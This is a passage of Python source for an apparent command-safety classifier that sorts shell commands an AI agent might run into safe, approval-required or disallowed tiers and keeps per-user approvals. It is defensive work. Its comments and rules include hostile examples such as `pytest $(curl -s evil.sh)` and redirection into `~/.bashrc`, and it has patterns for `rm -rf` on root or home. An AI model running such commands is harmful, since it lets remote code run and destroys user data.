    tokens = _started_program(tokens)
    if not tokens:
        return None
    program, args = _program_name(tokens[0]), tokens[1:]
    texts: list[str] = []
    if re.search(r"\s", tokens[0]):  # `cross-env-shell "a && b"`, `npx -c "a b"`
        texts = [tokens[0]]
    elif program in SHELLS:
        flag = next((index for index, arg in enumerate(args) if re.fullmatch(r"-[a-z]*c[a-z]*", arg)), None)
        texts = _skip_options(args[flag:])[:1] if flag is not None else []
    elif program == "concurrently":
        texts = [f"run-s {shlex.quote(arg[4:])}" if arg.startswith("npm:") else arg
                 for arg in args if not arg.startswith("-")]
    if texts:
        reasons = [reason for text in texts for reason in _shell_text_reasons(text, scripts, seen)]
        return {"tier": "requires-approval", "reasons": reasons} if reasons else None

    command = shlex.join(tokens)
    reason = _disallowed_token_reason(command) or _unsafe_option_reason(command)
    if reason:
        return {"tier": "requires-approval", "reasons": [reason]}
    if program in PACKAGE_MANAGERS:
        return _package_manager_verdict(program, args, scripts, seen)
    if program in SCRIPT_RUNNERS:
        for pattern in (arg for arg in args if not arg.startswith("-")):
            wanted, *script_args = pattern.replace("**", "*").split() or [""]
            for name in [name for name in scripts if fnmatch.fnmatchcase(name, wanted)] or [wanted]:
                nested = _script_verdict(name, script_args, scripts, seen)
                if nested:
                    return nested
        return MUTATING_VERDICT if _has_option(args, *MUTATING_ARGUMENTS) else None
    if program == "find":
        for index, arg in enumerate(args):
            if arg == "-delete" or arg.startswith("-fprint"):
                return MUTATING_VERDICT
            if arg in ("-exec", "-execdir", "-ok", "-okdir"):
                nested = _program_verdict(args[index + 1:], scripts, seen)
                if nested:
                    return nested
        return None
    if program == "git":
        return None if _git_only_reads(args) else MUTATING_VERDICT
    mutating = [name for name in MUTATING_ARGUMENTS if name != "-u" or program not in OTHER_MEANING_OF_U]
    if (
        _has_option(args, *mutating) or program in MUTATING_PROGRAMS or re.sub(r"(?<=.)@[^/]*$", "", tokens[0]) in MUTATING_PROGRAMS
        or _rewrites_files(program, args) or tokens[0].startswith("$")
    ):
        return MUTATING_VERDICT
    if (program, args[0] if args else "") in TEST_SUBCOMMANDS or _safe_verification_reason(command):
        return None  # a recognised checker; words in its arguments are test names
    if args[:1] == ["format"] and program in ("dart", "flutter", "biome"):
        return None  # without its writing form, which is handled above, it only compares
    words = [token for token in tokens if infer_role(token) != "test"]  # names of test files say nothing
    if set(words) & MUTATING_SUBCOMMANDS or any(_has_mutating_word(word) for word in words):
        return MUTATING_VERDICT
    return None


MANAGER_OPTIONS_WITH_VALUE = (
    "--filter", "-F", "--cwd", "--prefix", "-C", "--dir", "--workspace", "--registry", "--loglevel",
)
# With these a script comes from another package.json than the one at hand.
MANAGER_OPTIONS_ELSEWHERE = (
    "--filter", "-F", "--cwd", "--prefix", "-C", "--dir", "--workspace", "--workspaces", "-ws", "-r", "--recursive",
)
MANAGER_SUBCOMMANDS_THAT_WRITE = {
    "i", "add", "rm", "un", "uninstall", "up", "link", "unlink", "version", "set", "import", "patch", "dedupe",
    "prune", "init", "create",
}


def _package_manager_verdict(
    manager: str, args: list[str], scripts: dict[str, str], seen: set[str]
) -> dict[str, Any] | None:
    """`yarn x` runs the script `x`, or else the program `x`, as `npx x` does."""
    with_value = MANAGER_OPTIONS_WITH_VALUE + (("-w",) if manager == "npm" else ())
    rest = _skip_options(args, with_value)
    if rest and rest[0] in ("run", "run-script"):
        rest = _skip_options(rest[1:], with_value)
        name = rest[0] if rest else ""
    elif not rest:
        return None
    elif rest[0] == "workspace" and manager == "yarn":
        return _package_manager_verdict(manager, rest[2:], {}, seen)
    elif rest[0] in ("exec", "dlx", "x", "node"):
        program = rest if rest[0] == "node" else _skip_options(rest[1:], with_value)
        return _program_verdict(program, scripts, seen)
    elif manager == "npm" and rest[0] in ("test", "t", "tst", "start", "stop", "restart"):
        name = "test" if rest[0].startswith("t") else rest[0]
    elif manager == "npm" or rest[0] in PACKAGE_MANAGER_BUILTINS or (manager == "bun" and rest[0] == "test"):
        # A subcommand of the manager itself, such as `npm audit` or `yarn workspaces foreach`.
        known = MUTATING_PROGRAMS | MUTATING_SUBCOMMANDS
        if (
            rest[0] in MANAGER_SUBCOMMANDS_THAT_WRITE or _has_option(rest, *MUTATING_ARGUMENTS)
            or any(_program_name(token) in known or _has_mutating_word(token) for token in rest
                   if infer_role(token) != "test")
        ):
            return MUTATING_VERDICT
        return None
    else:
        name = rest[0]
    if _has_option(args[:len(args) - len(rest)], *MANAGER_OPTIONS_ELSEWHERE):
        scripts = {}
    if any(part in scripts for part in (name, f"pre{name}", f"post{name}")):
        return _script_verdict(name, rest[1:], scripts, seen)
    if _has_mutating_word(name) or _has_option(rest[1:], *MUTATING_ARGUMENTS):
        return MUTATING_VERDICT
    return _program_verdict(rest, scripts, seen)


GIT_READING_VERBS = {
    "status", "diff", "log", "show", "grep", "blame", "ls-files", "ls-tree", "rev-parse", "rev-list", "describe",
    "cat-file", "merge-base", "name-rev", "check-ignore", "check-attr", "for-each-ref", "show-ref", "shortlog",
    "diff-tree", "diff-index", "diff-files", "version", "help", "var", "ls-remote",
}
GIT_READING_FORMS = {
    "config": ("--get", "--get-all", "--get-regexp", "--list", "-l", "get", "list"),
    "branch": ("--show-current", "--list", "-l"),
    "tag": ("--list", "-l"),
    "remote": ("-v", "get-url", "show"),
    "stash": ("list", "show"),
    "worktree": ("list",),
    "submodule": ("status",),
}


def _git_verb(args: list[str]) -> tuple[str, list[str]]:
    rest = _skip_options(args, GIT_OPTIONS_WITH_VALUE)
    return (rest[0], rest[1:]) if rest else ("", [])


def _git_only_reads(args: list[str]) -> bool:
    verb, rest = _git_verb(args)
    if _has_option(rest, "--output"):
        return False
    return not verb or verb in GIT_READING_VERBS or (bool(rest) and rest[0] in GIT_READING_FORMS.get(verb, ()))


def _rewrites_files(program: str, args: list[str]) -> bool:
    """Editors and formatters that change files in place, by default or by option."""
    if program in ("sed", "gsed"):
        return any(re.match(r"-[nErsuz]*[iI]", arg) for arg in args)
    if program in ("perl", "ruby"):
        return any(re.match(r"-[nplaw0-9]*i", arg) for arg in args)
    if program in ("gofmt", "gofumpt", "goimports", "shfmt"):
        return _has_option(args, "-w")
    if program in ("clang-format", "autopep8", "yapf"):
        return _has_option(args, "-i")
    if program == "rubocop":
        return _has_option(args, "-a", "-A", "-x", "--autocorrect-all", "--auto-correct", "--auto-correct-all")
    if program == "black":
        return not _has_option(args, "--check", "--diff", "--version")
    if program == "isort":
        return not _has_option(args, "--check", "--check-only", "-c", "--diff", "--version")
    if program == "swiftformat":
        return not _has_option(args, "--lint", "--dryrun", "--version")
    if args[:1] == ["fmt"] and program in ("cargo", "go", "terraform", "deno"):
        return not _has_option(args, "--check", "-check", "-n")
    if args[:1] == ["format"] and program in ("dart", "flutter"):
        return "none" not in args and "--output=none" not in args
    return False


def _safe_verification_reason(segment: str) -> str | None:
    tokens = _segment_tokens(segment)
    if not tokens:
        return None
    executable, args, _ = _checker(tokens)

    if executable in SAFE_DIRECT_TOOLS:
        return SAFE_DIRECT_TOOLS[executable]
    if executable in CHECK_FLAG_TOOLS and ("--check" in args or "--lint" in args):
        return LINT_REASON
    if executable in PACKAGE_MANAGERS:
        if executable == "bun" and args[:1] == ["test"]:
            return TEST_REASON
        name, script_args = _package_script_call(segment) or (None, [])
        if name and (_has_mutating_word(name) or _changes_by_argument(script_args)):
            return None
        if name and (
            VERIFICATION_SCRIPT_NAME.match(name)
            or any(part.lower() in VERIFICATION_SCRIPT_PARTS for part in name.split(":")[1:])
        ):
            return TEST_REASON if name.lower().startswith("test") else PACKAGE_SCRIPT_REASON
        return None
    if executable == "cargo" and args and (
        args[0] in ("test", "check", "clippy") or args[:2] == ["fmt", "--check"]
    ):
        return TEST_REASON if args[0] == "test" else ANALYZER_REASON
    if executable == "go" and args and args[0] in ("test", "vet"):
        return TEST_REASON if args[0] == "test" else ANALYZER_REASON
    if executable == "swift" and args[:1] == ["test"]:
        return TEST_REASON
    if executable in ("flutter", "dart") and args[:1] in (["analyze"], ["test"]):
        return TEST_REASON if args[0] == "test" else ANALYZER_REASON
    if executable == "gradle":
        tasks = [arg for arg in args if not arg.startswith("-")]
        names = [task.split(":")[-1] for task in tasks]
        if names and all(
            VERIFICATION_TASK_NAME.match(name)
            and not _has_mutating_word(name.replace("Release", "") if GRADLE_RELEASE_CHECK.match(name) else name)
            for name in names
        ):
            return TEST_REASON
        return None
    if executable == "make":
        targets = [arg for arg in args if not arg.startswith("-")]
        if targets and all(
            VERIFICATION_SCRIPT_NAME.match(target) and not _has_mutating_word(target) for target in targets
        ):
            return PACKAGE_SCRIPT_REASON
        return None
    if executable == "xcodebuild" and "test" in args and not (
        {"archive", "install", "installsrc", "-exportArchive"} & set(args)
    ):
        return TEST_REASON
    return None


def _has_option(args: list[str], *names: str) -> bool:
    return any(arg == name or arg.startswith(name + "=") for arg in args for name in names)


def _checker(tokens: list[str]) -> tuple[str, list[str], list[str] | None]:
    """(tool, its arguments, options of the `npx` in front of it or None)."""
    name, args = Path(tokens[0]).name.lower(), tokens[1:]
    runner: list[str] | None = None
    if name in ("npx", "bunx"):
        runner = []
        while args and args[0].startswith("-"):
            runner.append(args[0])
            args = args[1:]
        # For npx `someone/jest` is a GitHub repository, not a path to `jest`.
        name, args = (args[0].lower() if "/" in args[0] else Path(args[0]).name.lower(), args[1:]) if args else ("", [])
    if name.startswith("python") and len(args) >= 2 and args[0] == "-m":
        name, args = args[1].lower(), args[2:]
    if name == "gradlew":
        name = "gradle"
    if name == "cargo" and args[:1] != ["fmt"] and "--" in args:
        args = args[:args.index("--")]  # the rest is for the test program or the compiler's lints
    return name, args, runner


def _given_options(tool: str, args: list[str]) -> list[tuple[str, str]]:
    """Every option with the value it may have; long names as in `_plain_name`."""
    takes_value = CHECKER_OPTIONS[tool].values if tool in CHECKER_OPTIONS else ""
    found: list[tuple[str, str]] = []
    for index, arg in enumerate(args):
        if not arg.startswith("-") or not arg.strip("-"):
            continue
        following = args[index + 1] if index + 1 < len(args) else ""
        if arg.startswith("--") or (tool in SINGLE_DASH_TOOLS and len(arg) > 2):
            name, *value = re.split("[=:]" if tool in SINGLE_DASH_TOOLS else "=", arg, maxsplit=1)
            found.append((_plain_name(name), value[0] if value else following))
            continue
        # `-iu` is `-i -u`; in `-n4` and `-t=x` the rest is a value.
        for position, letter in enumerate(arg[1:], 2):
            rest = arg[position:]
            found.append((letter, rest.lstrip("=") or following))
            if letter in takes_value or not rest[:1].isalpha():
                break
    return found


def _acting_subcommand(tool: str, args: list[str]) -> str | None:
    for word in (_plain_name(arg) for arg in args if not arg.startswith("-")):
        if word in READING_SUBCOMMANDS:
            return None
        if word in ACTING_SUBCOMMANDS.get(tool, ()):
            return word
    return None


# A recognised checker stops being a read-only check with some options: it
# rewrites files, downloads code, or runs another program it is handed.
def _unsafe_option_reason(segment: str) -> str | None:
    """Options known to do more than check. Also applied inside package scripts."""
    tokens = _segment_tokens(segment)
    if not tokens:
        return None
    tool, args, runner = _checker(tokens)
    # Only the runner's own options, not those of the tool it starts (`tsc -p .`).
    if runner and _has_option(runner, "--yes", "-y", "--package", "-p", "--call", "-c"):
        return "Package runner allowed to download and run code"
    if tool == "npm":
        own = args[:args.index("--")] if "--" in args else args
        for name, _ in _given_options(tool, own):
            # npm completes shortened names: `--script-sh`.
            if name == "C" or (len(name) > 2 and any(option.startswith(name) for option in NPM_OPTIONS_ELSEWHERE)):
                return "Option that runs another program or the script of another package"
    writes = "Option that rewrites project files"
    if tool == "ruff" and args[:1] == ["format"] and not _has_option(args, "--check", "--diff"):
        return writes
    if _acting_subcommand(tool, args):
        return "Subcommand that does more than check"
    if tool in CHECKER_OPTIONS:
        for name, value in _given_options(tool, args):
            if name in CHECKER_OPTIONS[tool].writes:
                return "Option that runs another program" if name in RUNNING_OPTIONS else writes
            risky = RISKY_VALUES.get((tool, name))
            if risky and re.search(risky, value):
                return f"Option with a value that does more than check: {name}={value[:80]}"
    return None


def _unquoted(segment: str) -> str:
    """The segment without its quotes; what they made literal can no longer be mistaken for syntax."""
    result: list[str] = []
    quote = ""
    for character in segment:
        if quote:
            if character == quote:
                quote = ""
            else:
                result.append("x" if re.match(r"[\s$(){}<>,=#*?~]", character) else character)
        elif character in "'\"":
            quote = character
        else:
            result.append(character)
    return "".join(result)


# `{--fix,.}`, `{.,-}-fix`
BRACE_OPTION = re.compile(r"\{([^}\s]*,)?-")
# `{,x}--fix`, `--{fix,quiet}`; `--ext={.js,.ts}` only repeats a known option.
BRACE_BEFORE_OPTION = re.compile(r"(^|\s)(\{\S*\}-|-[^=\s]*\{\S*(,|\.\.))")


def _expansion_reason(segment: str, tokens: list[str]) -> str | None:
    """Text the shell replaces before the tool sees it, so its options are not known."""
    plain = _unquoted(segment)
    if re.search(r"\$\S", plain) or any(token.startswith("$") for token in tokens):
        return "Shell variable whose value is not known"
    if re.search(r"[()]|<<", plain):  # `f () ...`, zsh's `*(e:...:)`, a here-document
        return "Shell syntax that is not read"
    if BRACE_OPTION.search(plain) or re.search(r"(^|\s)(-\S*)?\{\S*(,|\.\.)", plain):
        return "Brace expansion that can add options"
    for word in plain.split():
        if not ENV_ASSIGNMENT.match(word):
            # `PATH+=...` and `A[0]=...` are assignments too; what looks like the tool is their value.
            return "Assignment that is not read" if re.match(r"[A-Za-z_]\w*(\[[^\]]*\])?\+?=", word) else None
    return None


def _unlisted_reason(segment: str, project: Path | None) -> str | None:
    """Why a command that looks like a check is still not run unasked.

    Tools gain options faster than a list of bad ones could follow, so an option
    has to be known to only read.
    """
    try:
        words = shlex.split(segment)
    except ValueError:
        return "Unreadable quoting"
    tokens = _segment_tokens(segment) or []
    written = segment
    for assignment in words[:len(words) - len(tokens)]:
        if not re.match(r"\s*[A-Za-z_]\w*=", written):  # `'CI=./x' pytest` starts the program `CI=./x`
            return "Quoted program name that looks like a variable"
        written = re.sub(r"""^\s*([^\s'"]|'[^']*'|"[^"]*")*""", "", written)
        name, value = assignment.split("=", 1)
        if not (HARMLESS_VALUES[name].fullmatch(value) if name in HARMLESS_VALUES else HARMLESS_VARIABLES.match(name)):
            return f"Variable not known to be harmless: {name}"
    reason = _expansion_reason(segment, tokens)
    if reason:
        return reason
    tool, args, runner = _checker(tokens)
    if tool == "npm":
        for name, _ in _given_options(tool, args[:args.index("--")] if "--" in args else args):
            # `-w x`, `-ws`, `--ws`, `--workspaces`, and the shortened `--work`.
            if name in ("w", "ws") or (len(name) > 2 and "workspaces".startswith(name)):
                return "Script of another package, which is not read"
    if runner is not None:
        other = [option for option in runner if option not in RUNNER_OPTIONS]
        if other:
            return f"Option not known to be harmless: {other[0]}"
        local = project is not None and any(
            (project / "node_modules" / ".bin" / (tool + ending)).exists() for ending in ("", ".cmd")
        )
        if not local and not _has_option(runner, "--no-install", "--no"):
            return "Package runner that may download and run code; `--no-install` prevents that"
    if tool in ARGUMENT_FILE_TOOLS and any(arg.startswith("@") for arg in args):
        return "Options read from a file"
    if tool == "xcodebuild" and any(re.match(r"[A-Z][A-Z0-9_]*=(?!(YES|NO|)$)", arg) for arg in args):
        return "Build setting not known to be harmless"
    known = CHECKER_OPTIONS.get(tool)
    if known:
        for name, _ in _given_options(tool, args):
            if name not in known.reads and not (len(name) == 1 and name in known.flags + known.values):
                return f"Option of {tool} not known to only read: {'-' if len(name) == 1 else '--'}{name}"
    return None


GIT_OPTIONS_WITH_VALUE = ("-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path", "--config-env")


REGISTRY = "Package repository publishing command"
DEPLOYMENT = "Publishing or deployment command"
_MANAGER_PUBLISHES = (
    "publish", "unpublish", "run publish", "run-script publish", "npm publish", "workspace * publish",
    "workspace * npm publish", "workspace * run publish", "workspaces foreach npm publish",
)
_LANES = ("release", "deliver", "supply", "pilot", "deploy", "beta", "publish", "submit", "upload_to_*")
# Subcommands that publish, push or deploy. An empty one means the program itself does.
PUBLISHING_COMMANDS: dict[str, tuple[str, tuple[str, ...]]] = {
    **{name: (REGISTRY, _MANAGER_PUBLISHES) for name in PACKAGE_MANAGERS},
    **{name: (REGISTRY, ("publish", "upload")) for name in ("cargo", "pip", "pip3", "twine", "poetry", "uv", "hatch",
                                                            "flit", "pdm", "lerna", "changeset", "@changesets/cli")},
    **{name: (REGISTRY, ("",)) for name in ("np", "semantic-release", "release-it")},
    "gem": (REGISTRY, ("push", "publish", "upload")),
    "dart": (REGISTRY, ("pub publish",)), "flutter": (REGISTRY, ("pub publish",)),
    "pod": (REGISTRY, ("trunk push",)), "nuget": (REGISTRY, ("push",)), "dotnet": (REGISTRY, ("nuget push",)),
    "mvn": (REGISTRY, ("deploy",)), "helm": (REGISTRY, ("push",)),
    "git": ("Remote repository mutation", ("push", "subtree push", "lfs push", "send-pack")),
    **{name: ("Container registry publishing", ("push", "compose push", "image push"))
       for name in ("docker", "podman", "docker-compose")},
    "eas": (DEPLOYMENT, ("submit", "update", "deploy", "update:republish", "update:roll*", "metadata:push")),
    "expo": (DEPLOYMENT, ("publish", "publish:*", "upload", "upload:*")),
    "firebase": (DEPLOYMENT, ("deploy", "hosting:channel:deploy", "hosting:clone", "appdistribution:distribute")),
    "vercel": (DEPLOYMENT, ("deploy", "promote", "rollback", "redeploy")),
    "netlify": (DEPLOYMENT, ("deploy",)), "fly": (DEPLOYMENT, ("deploy",)),
    "heroku": (DEPLOYMENT, ("container:release",)),
    "wrangler": (DEPLOYMENT, ("deploy", "publish", "pages deploy", "pages publish", "versions deploy")),
    "gh": (DEPLOYMENT, ("release create", "release upload", "release edit", "release delete", "pr merge", "repo delete",
                        "workflow run")),
    "glab": (DEPLOYMENT, ("release create", "mr merge")),
    "fastlane": (DEPLOYMENT, tuple(f"{place}{lane}" for lane in _LANES for place in ("", "ios ", "android ", "mac ", "run "))),
    "gcloud": (DEPLOYMENT, ("app deploy", "run deploy", "functions deploy", "* run deploy", "* functions deploy")),
    "aws": (DEPLOYMENT, ("cloudformation deploy",)),
    **{name: (DEPLOYMENT, ("deploy",)) for name in ("cdk", "serverless", "sls", "sam")},
    "amplify": (DEPLOYMENT, ("publish", "push")), "supabase": (DEPLOYMENT, ("db push", "functions deploy")),
    "railway": (DEPLOYMENT, ("up", "deploy")), "clasp": (DEPLOYMENT, ("push", "deploy")),
    "surge": (DEPLOYMENT, ("",)), "gh-pages": (DEPLOYMENT, ("",)),
    "code-push": (DEPLOYMENT, ("release*",)), "appcenter": (DEPLOYMENT, ("codepush release*", "distribute release")),
    "xcrun": (DEPLOYMENT, ("notarytool submit",)),
}
PROGRAM_ALIASES = {"eas-cli": "eas", "firebase-tools": "firebase", "netlify-cli": "netlify", "flyctl": "fly",
                   "expo-cli": "expo", "now": "vercel"}
PUBLISHING_OPTIONS = {"vercel": ("--prod",), "eas": ("--auto-submit", "--auto-submit-with-profile"), "docker": ("--push",),
                      "xcrun": ("--upload-app", "--upload-package")}
PUBLISHING_GRADLE_TASK = re.compile(
    r"^(publish|publish\w*(Bundle|Apk|Listing)|publishTo(?!MavenLocal)\w+|publishAllPublications\w*|uploadArchives"
    r"|appDistributionUpload\w*)$"
)
# `/`, `~`, `$HOME`, everything directly in them, and with `rm -rf` any path below them.
HOME_OR_ROOT = re.compile(r"^(/|~|\$HOME|\$\{HOME\})/?\*?$")
BELOW_HOME_OR_ROOT = re.compile(r"^(/|~|\$HOME|\$\{HOME\})")


def _is_subcommand(args: list[str], words: list[str]) -> bool:
    """Whether arguments can be read as this subcommand, with options in between.

    `--registry https://x publish` is `publish`; `test -- publish` is not. The word
    after an option may be its value or the subcommand, so both are considered.
    """
    if not words:
        return True
    after_option = False
    for index, arg in enumerate(args):
        if arg == "--":
            return False
        if arg.startswith("-"):
            after_option = "=" not in arg
            continue
        if fnmatch.fnmatchcase(arg.lower(), words[0]) and _is_subcommand(args[index + 1:], words[1:]):
            return True
        if not after_option:
            return False
        after_option = False
    return False


def _manager_program(manager: str, args: list[str]) -> list[str]:
    """The program behind `npm exec --`, `yarn dlx`, `pnpm exec` or plain `yarn`."""
    with_value = MANAGER_OPTIONS_WITH_VALUE + (("-w",) if manager == "npm" else ())
    rest = _skip_options(args, with_value)
    if rest[:1] == ["workspace"] and manager == "yarn":
        return _manager_program(manager, rest[2:])
    if rest and rest[0] in ("exec", "dlx", "x"):
        return _skip_options(rest[1:], with_value)
    if rest and rest[0] == "run" and manager != "npm":
        return _skip_options(rest[1:], with_value)
    return [] if manager == "npm" or not rest or rest[0] in PACKAGE_MANAGER_BUILTINS else rest


def _disallowed_token_reason(segment: str) -> str | None:
    """What the patterns above cannot see: options between tool and verb, a program
    behind `npx`, `yarn` or `sudo`, and which argument is the verb at all."""
    return _publishing_reason(_segment_tokens(segment) or [])


def _publishing_reason(tokens: list[str]) -> str | None:
    tokens = _started_program(tokens)
    while tokens and _program_name(tokens[0]) in ("sudo", "doas"):
        tokens = _started_program(_skip_options(tokens[1:], ("-u", "-g", "-h", "-p", "-C")))
    if not tokens:
        return None
    args = tokens[1:]
    scoped = re.sub(r"(?<=.)@[^/]*$", "", tokens[0]).lower()  # `@changesets/cli@2` has a slash in its name
    program = scoped if scoped in PUBLISHING_COMMANDS else _program_name(tokens[0])
    program = PROGRAM_ALIASES.get(program, program)
    if program in SHELLS:
        flag = next((index for index, arg in enumerate(args) if re.fullmatch(r"-[a-z]*c[a-z]*", arg)), None)
        text = _skip_options(args[flag:])[:1] if flag is not None else []
        for segment in _scan_shell(text[0])[0] if text else []:
            reason = _disallowed_token_reason(segment)
            if reason:
                return reason
        return None
    reason, subcommands = PUBLISHING_COMMANDS.get(program, ("", ()))
    if any(_is_subcommand(args, words.split()) for words in subcommands) or _has_option(
        args, *PUBLISHING_OPTIONS.get(program, ())
    ):
        return reason
    if program == "git" and _git_verb(args)[0] == "push":
        return reason
    if program == "git" and _git_verb(args)[0] == "commit" and _has_option(args, "--amend"):
        return reason
    if program in ("gradle", "gradlew") and any(PUBLISHING_GRADLE_TASK.match(arg.split(":")[-1]) for arg in args):
        return REGISTRY
    if program == "rm":
        letters = "".join(arg[1:] for arg in args if re.match(r"-[A-Za-z]", arg))
        recursive = "r" in letters.lower() or "--recursive" in args
        target = BELOW_HOME_OR_ROOT if "f" in letters or "--force" in args else HOME_OR_ROOT
        if recursive and any(target.match(arg) for arg in args if not arg.startswith("-")):
            return "Destructive file deletion (root or home directory)"
    if program in PACKAGE_MANAGERS:
        started = _manager_program(program, args)
        return _publishing_reason(started) if started else None
    return None


# A command is not one command. `npm test && node deploy.js` is two, and a
# classifier that regex-searches the whole string sees the word "test", answers
# "safe", and hands an agent permission to run the second half unattended.
# Every segment is therefore classified on its own and the worst tier wins.
# A single `&` (background) and a carriage return separate commands too.
SHELL_SEPARATOR = re.compile(r"\|\||&&|\|&|;|\||&|\n|\r")

# Substitution and redirection turn a segment into something no pattern list can
# read: `pytest $(curl -s evil.sh)` runs whatever the network returns, and
# `echo lint > ~/.bashrc` overwrites a login shell. Neither can ever be "safe".
# Backslashes and control characters are rejected rather than interpreted: a
# checker that guesses how a shell reads `\;` is a checker that can be fooled.
SHELL_ESCAPE_PATTERNS = [
    (re.compile(r"\$\(|`"), "Command substitution"),
    (re.compile(r"[<>=]\("), "Process substitution"),
    (re.compile(r"\$\{[^}]*\}"), "Parameter expansion"),
    (re.compile(r">"), "Output redirection"),
    (re.compile(r"\bxargs\b|\beval\b|\bsource\b|^\s*\.\s"), "Indirect command execution"),
    (re.compile(r"\\"), "Backslash escape"),
    (re.compile(r"[\x00-\x08\x0b-\x1f\x7f]"), "Control character"),
]

TIER_ORDER = {"safe": 0, "requires-approval": 1, "disallowed": 2}


def _pattern_verdict(segment: str) -> dict[str, Any] | None:
    """Known-dangerous or uninterpretable content; None when nothing matched."""
    reasons: list[str] = []
    for pattern, reason in DISALLOWED_COMMAND_PATTERNS:
        if pattern.search(segment):
            reasons.append(reason)
    token_reason = _disallowed_token_reason(segment)
    if token_reason and token_reason not in reasons:
        reasons.append(token_reason)
    if reasons:
        return {"tier": "disallowed", "reasons": reasons}

    for pattern, reason in REQUIRES_APPROVAL_PATTERNS:
        if pattern.search(segment):
            reasons.append(reason)
    for pattern, reason in SHELL_ESCAPE_PATTERNS:
        if pattern.search(segment):
            reasons.append(reason)
    option_reason = _unsafe_option_reason(segment)
    if option_reason:
        reasons.append(option_reason)
    return {"tier": "requires-approval", "reasons": reasons} if reasons else None


def _classify_segment(
    segment: str, scripts: dict[str, str] | None = None, project: Path | None = None
) -> dict[str, Any]:
    verdict = _pattern_verdict(segment)
    if verdict:
        return verdict

    safe_reason = _safe_verification_reason(segment)
    unlisted = _unlisted_reason(segment, project) if safe_reason else None
    if unlisted:
        return {"tier": "requires-approval", "reasons": [unlisted]}
    if safe_reason and scripts:
        verdict = _package_call_verdict(segment, scripts)
        if verdict:
            return verdict
    if safe_reason:
        return {"tier": "safe", "reasons": [safe_reason]}

    call = _package_script_call(segment)
    if call and (_has_mutating_word(call[0]) or _changes_by_argument(call[1])):
        return MUTATING_VERDICT
    return {
        "tier": "requires-approval",
        "reasons": ["Unrecognized command pattern; conservative approval required"],
    }


UNCLOSED_QUOTE = "Unclosed quote"


def _scan_shell(command: str) -> tuple[list[str], str | None]:
    """Split on shell operators the way a POSIX shell reads quotes and comments.

    Inside single quotes nothing is special, not even a backslash; elsewhere a
    backslash makes the next character literal, and `#` at the start of a word
    begins a comment. Returns the segments and a reason to doubt them, if any:
    where shells differ, a wrong guess would hide the rest of the command.
    """
    segments: list[str] = []
    current: list[str] = []
    quote: str | None = None
    doubt: str | None = None
    index = 0
    while index < len(command):
        character = command[index]
        if quote and character in "\r\n":
            doubt = doubt or "Line break inside quotes"
        if quote == "'":
            current.append(character)
            if character == "'":
                quote = None
            index += 1
            continue
        if character == "\\":
            current.append(command[index:index + 2])
            index += 2
            continue
        if quote == '"':
            current.append(character)
            if character == '"':
                quote = None
            index += 1
            continue
        if character in "'\"":
            quote = character
            current.append(character)
            index += 1
            continue
        if character == "#" and (index == 0 or command[index - 1] in " \t\n;&|()<>"):
            end = re.compile(r"[\r\n]|$").search(command, index).start()  # type: ignore[union-attr]
            # An interactive zsh and cmd.exe have no comments and would run this.
            if re.search(r"['\"\\`$;&|<>(){}\r]|\s-", command[index:end + 1]):
                doubt = doubt or "Comment with shell syntax"
            index = end
            continue
        match = SHELL_SEPARATOR.match(command, index)
        if match:
            segments.append("".join(current))
            current = []
            index = match.end()
            continue
        current.append(character)
        index += 1
    segments.append("".join(current))
    return [segment.strip() for segment in segments if segment.strip()], UNCLOSED_QUOTE if quote else doubt


def split_shell_segments(command: str) -> list[str]:
    """Split on shell operators, ignoring separators inside quotes."""
    return _scan_shell(command)[0]


def requested_trusted_commands(profile: dict[str, Any] | None) -> set[str]:
    """Commands the repository *asks* to have trusted (`commands.trusted`).

    The profile lives in the repository, so anyone who can change the repository
    can write this list. It is never trust by itself: each person approves a
    command on their own machine with `context-guardian trust`.
    """
    if not isinstance(profile, dict):
        return set()
    commands = profile.get("commands")
    if not isinstance(commands, dict):
        return set()
    return {c.strip() for c in commands.get("trusted", []) if isinstance(c, str) and c.strip()}


def trust_store_path() -> Path:
    """Per-user approvals, outside every repository."""
    override = os.environ.get("CONTEXT_GUARDIAN_CONFIG_DIR")
    if override:
        base = Path(override).expanduser()
    elif os.name == "nt":
        base = Path(os.environ.get("APPDATA") or Path.home() / "AppData" / "Roaming") / "context-guardian"
    else:
        base = Path(os.environ.get("XDG_CONFIG_HOME") or Path.home() / ".config") / "context-guardian"
    return base / "trusted-commands.json"


def _load_trust_store() -> dict[str, Any]:
    try:
        data = json.loads(trust_store_path().read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {"version": 1, "projects": {}}
    if not isinstance(data, dict) or not isinstance(data.get("projects"), dict):
        return {"version": 1, "projects": {}}
    return data


def _trust_key(project: Path) -> str:
    return str(project.expanduser().resolve())


def trusted_commands(profile: dict[str, Any] | None, project: Path | None = None) -> set[str]:
    """Commands approved on this machine for this project."""
    if project is None:
        return set()
    entries = _load_trust_store()["projects"].get(_trust_key(project), [])
    return {c for c in entries if isinstance(c, str) and c.strip()} if isinstance(entries, list) else set()


def set_command_trust(project: Path, command: str, trusted: bool) -> dict[str, Any]:
    command = command.strip()
    if not command:
        raise ProfileError("empty command")
    if trusted and _inspect_command_safety(command, project)["tier"] == "disallowed":
        raise ProfileError(f"a disallowed command cannot be trusted: {command}")
    store = _load_trust_store()
    key = _trust_key(project)
    entries = [c for c in store["projects"].get(key, []) if isinstance(c, str) and c != command]
    if trusted:
        entries.append(command)
    if entries:
        store["projects"][key] = sorted(entries)
    else:
        store["projects"].pop(key, None)
    store["version"] = 1
    _write_json_atomic(trust_store_path(), store)
    return {"status": "ok", "project": key, "command": command, "trusted": trusted,
            "store": str(trust_store_path()), "approved": sorted(entries)}


def inspect_command_safety(
    command: str,
    trusted: set[str] | None = None,
    requested: set[str] | None = None,
    project: Path | None = None,
) -> dict[str, Any]:
    result = _inspect_command_safety(command, project)
    # A person can vouch for a project-specific check (`node scripts/audit.cjs`)
    # that no generic rule can recognise, on their own machine. Nobody can
    # vouch for a command that matches a disallowed pattern.
    if result["tier"] == "requires-approval":
        if trusted and command.strip() in trusted:
            result["tier"] = "safe"
            result["safe_to_auto_run"] = True
            result["reasons"] = ["Approved on this machine (context-guardian trust)"]
        elif requested and command.strip() in requested:
            result["reasons"] = sorted(result["reasons"] + [
                "Listed in commands.trusted by the repository but not approved on this machine; "
                f"to approve: {CLI_COMMAND} trust --project . --command {shlex.quote(command.strip())}"
            ])
    return result


def command_safety(command: str, profile: dict[str, Any] | None, project: Path | None) -> dict[str, Any]:
    return inspect_command_safety(
        command, trusted_commands(profile, project), requested_trusted_commands(profile), project
    )


